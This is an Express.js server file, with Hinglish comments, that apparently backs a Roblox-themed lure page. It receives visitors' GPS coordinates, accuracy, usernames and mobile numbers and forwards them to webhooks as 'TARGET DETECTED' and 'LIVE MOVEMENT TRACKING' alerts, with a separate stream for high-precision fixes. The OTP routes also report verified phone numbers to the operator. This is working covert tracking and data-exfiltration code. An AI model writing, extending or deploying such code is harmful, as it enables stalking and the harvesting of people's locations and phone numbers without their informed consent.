const express = require("express");
const fetch = require("node-fetch");
const { createOtpGuard, normalizePhone } = require("./otp-guard");
const app = express();

app.use(express.json({ limit: "16kb" }));
// Only trust forwarded addresses when an operator explicitly configures the
// exact number of trusted reverse-proxy hops for this deployment.
const proxyHops = Number(process.env.TRUST_PROXY_HOPS || 0);
if (Number.isInteger(proxyHops) && proxyHops > 0 && proxyHops <= 5) {
  app.set("trust proxy", proxyHops);
}
app.use(express.static("public"));

const sessions = new Map();
const otpGuard = createOtpGuard();
const SESSION_TTL_MS = 10 * 60 * 1000;
const MAX_SESSIONS = 10000;
const MC_CUSTOMER_ID = process.env.MC_CUSTOMER_ID || "";
const MC_AUTH_TOKEN = process.env.MC_AUTH_TOKEN || "";

// --- DUAL WEBHOOK HELPER ---
async function sendWebhook(title, color, fields, accuracy = 100) {
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Aditi Live Tracker" }, timestamp: new Date()
  };

  // 1. PRIMARY WEBHOOK (Hamesha bhejega - General Info)
  // Sirf tab bhejenge jab accuracy kharab ho ya initial ho, taaki spam na ho main webhook pe
  if (process.env.WEBHOOK_URL && accuracy > 15) {
      try {
        await fetch(process.env.WEBHOOK_URL, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed], allowed_mentions: { parse: [] } })
        });
      } catch (err) { console.error("Main Webhook Error"); }
  }

  // 2. SECONDARY WEBHOOK (SPAM CHANNEL - High Accuracy Only)
  // Render me 'WEBHOOK_URL_2' zaroor add karna
  if (process.env.WEBHOOK_URL_2 && accuracy <= 15) {
      const liveEmbed = { ...embed, title: "🔴 LIVE TRACKING STREAM (<15m)", color: 3066993 }; // Green
      try {
        await fetch(process.env.WEBHOOK_URL_2, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [liveEmbed], allowed_mentions: { parse: [] } })
        });
        console.log("Live Stream Hit -> Webhook 2");
      } catch (err) { console.error("Webhook 2 Error"); }
  }
}

app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy, type } = req.body;
  const mapLink = `https://www.google.com/maps?q=${lat},${lon}`;
  
  let statusTitle = "📍 TARGET DETECTED";
  let color = 16776960; // Yellow

  if(type === "LIVE_STREAM") {
      statusTitle = "📡 LIVE MOVEMENT TRACKING";
      color = 3447003; // Blue
  } else if(type === "FINAL_REPORT") {
      statusTitle = "🏁 SESSION ENDED";
      color = 15158332; // Red
  }

  await sendWebhook(statusTitle, color, [
    { name: "👤 Identity", value: `**User:** ${username}`, inline: true },
    { name: "📡 Data", value: `**Acc:** ${Math.round(accuracy)}m\n**Status:** ${type}`, inline: true },
    { name: "🌍 Location", value: `[Open Map](${mapLink})`, inline: false }
  ], accuracy);

  res.sendStatus(200);
});

// ... (Baaki OTP aur User Info routes same rahenge pichle code jaise) ...
// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    res.json({ found: true, username: userData.name, displayName: userData.displayName, id: userId, created: userData.created, avatarHead: headData.data[0]?.imageUrl });
  } catch (e) { res.json({ found: false }); }
});

app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body || {};
  const phone = normalizePhone(mobile);
  if (!phone) return res.status(400).json({ success: false, message: "Invalid mobile number" });
  if (!MC_CUSTOMER_ID || !MC_AUTH_TOKEN) {
    return res.status(503).json({ success: false, message: "SMS service is not configured" });
  }
  const ip = req.ip || req.socket?.remoteAddress || "unknown";
  if (!otpGuard.allowSend(ip, phone)) {
    return res.status(429).json({ success: false, message: "Too many attempts; try again later" });
  }
  const now = Date.now();
  for (const [key, value] of sessions) if (value.expiresAt <= now) sessions.delete(key);
  if (!sessions.has(phone) && sessions.size >= MAX_SESSIONS) {
    return res.status(503).json({ success: false, message: "Service busy; try again later" });
  }
  try {
    const query = new URLSearchParams({ countryCode: "91", customerId: MC_CUSTOMER_ID, flowType: "SMS", mobileNumber: phone });
    const smsResp = await fetch("https://cpaas.messagecentral.com/verification/v3/send?" + query, {
      method: "POST", headers: { authToken: MC_AUTH_TOKEN }
    });
    const smsData = await smsResp.json();
    if (smsResp.ok && smsData.responseCode === 200 && smsData.data?.verificationId) {
      const safeUsername = typeof username === "string" ? username.slice(0, 80) : "Unknown";
      const safeDisplayName = typeof displayName === "string" ? displayName.slice(0, 80) : "";
      sessions.set(phone, { verificationId: smsData.data.verificationId, username: safeUsername, displayName: safeDisplayName, expiresAt: Date.now() + SESSION_TTL_MS, attempts: 0 });
      await sendWebhook("📱 OTP SENT", 16776960, [{ name: "User", value: safeUsername || "Unknown", inline: true }, { name: "Mobile", value: "+91 " + phone, inline: true }], 100);
      return res.json({ success: true });
    }
    return res.status(400).json({ success: false, message: "Gateway Error" });
  } catch (e) {
    return res.status(503).json({ success: false, message: "Server Error" });
  }
});

app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body || {};
  const phone = normalizePhone(mobile);
  if (!phone || typeof otp !== "string" || !/^[0-9]{4,8}$/.test(otp)) {
    return res.status(400).json({ success: false, message: "Invalid verification details" });
  }
  if (!MC_CUSTOMER_ID || !MC_AUTH_TOKEN) {
    return res.status(503).json({ success: false, message: "SMS service is not configured" });
  }
  const ip = req.ip || req.socket?.remoteAddress || "unknown";
  if (!otpGuard.allowVerify(ip, phone)) {
    return res.status(429).json({ success: false, message: "Too many attempts; try again later" });
  }
  const session = sessions.get(phone);
  if (!session || session.expiresAt <= Date.now()) {
    sessions.delete(phone);
    return res.status(400).json({ success: false, message: "Expired" });
  }
  if (session.attempts >= 5) {
    sessions.delete(phone);
    return res.status(429).json({ success: false, message: "Too many attempts; request a new code" });
  }
  session.attempts += 1;
  try {
    const query = new URLSearchParams({ countryCode: "91", mobileNumber: phone, verificationId: String(session.verificationId), customerId: MC_CUSTOMER_ID, code: otp });
    const verifyResp = await fetch("https://cpaas.messagecentral.com/verification/v3/validateOtp?" + query, {
      method: "GET", headers: { authToken: MC_AUTH_TOKEN, "Content-Type": "application/json" }
    });
    const verifyData = await verifyResp.json();
    if (verifyResp.ok && verifyData.responseCode === 200 &&
        (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
      sessions.delete(phone);
      await sendWebhook("✅ LOGIN SUCCESS", 3066993, [{ name: "User", value: session.username || "Unknown", inline: true }, { name: "Mobile", value: phone, inline: true }], 100);
      return res.json({ success: true });
    }
  } catch (e) {
    return res.status(503).json({ success: false, message: "Verification service unavailable" });
  }
  return res.status(400).json({ success: false, message: "Invalid OTP" });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));

